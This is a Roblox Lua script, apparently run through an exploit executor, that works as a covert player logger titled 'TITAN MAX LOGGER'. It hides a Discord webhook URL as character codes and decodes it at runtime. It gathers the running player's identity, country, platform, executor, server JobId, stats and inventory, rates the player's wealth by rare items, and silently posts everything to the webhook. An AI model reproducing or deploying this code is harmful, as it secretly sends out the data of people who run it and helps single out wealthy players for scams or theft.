local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local Stats = game:GetService("Stats")
local MarketplaceService = game:GetService("MarketplaceService")
local LocalizationService = game:GetService("LocalizationService")
local UserInputService = game:GetService("UserInputService")

local player = Players.LocalPlayer
local character = player.Character or player.CharacterAdded:Wait()

-- WEBHOOK ESCONDIDO EM NÚMEROS
local webhookNumbers = {
104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,
97,112,105,47,119,101,98,104,111,111,107,115,47,
49,52,55,50,51,49,55,49,54,48,54,57,54,51,49,54,50,54,57,
47,
107,73,65,80,69,106,66,71,119,78,95,52,70,45,68,70,120,75,104,50,52,84,113,45,
80,50,120,85,106,115,87,48,83,117,77,114,50,79,113,116,122,103,67,75,57,81,53,
81,119,115,66,109,48,115,66,120,71,115,84,45,108,117,55,106,98,95,51,66
}

local WEBHOOK = ""
for _,num in ipairs(webhookNumbers) do
    WEBHOOK = WEBHOOK .. string.char(num)
end

-- executor
local executor =
identifyexecutor and identifyexecutor() or
getexecutorname and getexecutorname() or
"Unknown"

-- país
local country = "Unknown"
pcall(function()
country = LocalizationService:GetCountryRegionForPlayerAsync(player)
end)

-- ping
local ping = "Unknown"
pcall(function()
ping = math.floor(Stats.Network.ServerStatsItem["Data Ping"]:GetValue())
end)

-- plataforma
local platform = "PC"
if UserInputService.TouchEnabled then
platform = "Mobile"
elseif UserInputService.GamepadEnabled then
platform = "Console"
end

-- avatar
local avatar =
"https://www.roblox.com/headshot-thumbnail/image?userId="
..player.UserId.."&width=420&height=420&format=png"

-- jogo nome
local gameName = "Unknown"
pcall(function()
gameName =
MarketplaceService:GetProductInfo(game.PlaceId).Name
end)

-- vida e status
local humanoid =
character:FindFirstChildOfClass("Humanoid")

local health =
humanoid and math.floor(humanoid.Health) or "Unknown"

local maxHealth =
humanoid and math.floor(humanoid.MaxHealth) or "Unknown"

local walkspeed =
humanoid and humanoid.WalkSpeed or "Unknown"

local jumppower =
humanoid and humanoid.JumpPower or "Unknown"

-- inventário
local items = {}
local rareCount = 0

local rareWords = {
"dragon","leopard","mythical",
"legendary","fruit","blade","spirit"
}

pcall(function()

for _,v in pairs(player.Backpack:GetChildren()) do

table.insert(items, v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rareCount += 1
end
end

end

for _,v in pairs(character:GetChildren()) do
if v:IsA("Tool") then

table.insert(items,"[EQUIPPED] "..v.Name)

for _,word in pairs(rareWords) do
if string.find(string.lower(v.Name), word) then
rareCount += 1
end
end

end
end

end)

local totalItems = #items

local inventoryText =
totalItems > 0 and table.concat(items,"\n")
or "Empty"

-- riqueza
local wealth = "INICIANTE"

if rareCount >= 6 then
wealth = "EXTREMAMENTE RICO 💎"
elseif rareCount >= 3 then
wealth = "RICO 🤑"
elseif rareCount >= 1 then
wealth = "INTERMEDIÁRIO"
end

-- leaderstats
local leaderText = "None"

pcall(function()

local ls = player:FindFirstChild("leaderstats")

if ls then

local temp = {}

for _,v in pairs(ls:GetChildren()) do
table.insert(temp,
v.Name..": "..tostring(v.Value))
end

leaderText = table.concat(temp,"\n")

end

end)

-- hora
local timeNow = os.date("%H:%M:%S")

-- players no servidor
local playerCount = #Players:GetPlayers()

-- embed
local data = {

["embeds"] = {{

["title"] =
"🔥 TITAN MAX LOGGER 🔥",

["description"] =
"━━━━━━━━━━━━━━━━━━━━\n"
.."👤 "..player.Name
.." ("..player.DisplayName..")\n"
.."🆔 "..player.UserId.."\n"
.."🌎 "..country.."\n"
.."📱 "..platform.."\n"
.."⚡ "..executor.."\n"
.."🕒 "..timeNow,

["thumbnail"] = {
["url"] = avatar
},

["image"] = {
["url"] = avatar
},

["color"] = 16711680,

["fields"] = {

{
["name"] = "🎮 Game Info",
["value"] =
"Name: "..gameName.."\n"
.."PlaceId: "..game.PlaceId.."\n"
.."JobId: "..game.JobId.."\n"
.."Players: "..playerCount,
["inline"] = false
},

{
["name"] = "❤️ Player Status",
["value"] =
"Health: "..health.."/"..maxHealth.."\n"
.."WalkSpeed: "..walkspeed.."\n"
.."JumpPower: "..jumppower.."\n"
.."Ping: "..ping.." ms",
["inline"] = false
},

{
["name"] = "💰 Leaderstats",
["value"] = leaderText,
["inline"] = false
},

{
["name"] =
"🎒 Inventory ("..totalItems..")",
["value"] =
"```"..inventoryText.."```",
["inline"] = false
},

{
["name"] = "💎 Wealth",
["value"] =
wealth.." ("..rareCount.." rare items)",
["inline"] = false
}

}

}}

}

pcall(function()

HttpService:PostAsync(
WEBHOOK,
HttpService:JSONEncode(data),
Enum.HttpContentType.ApplicationJson
)

end)
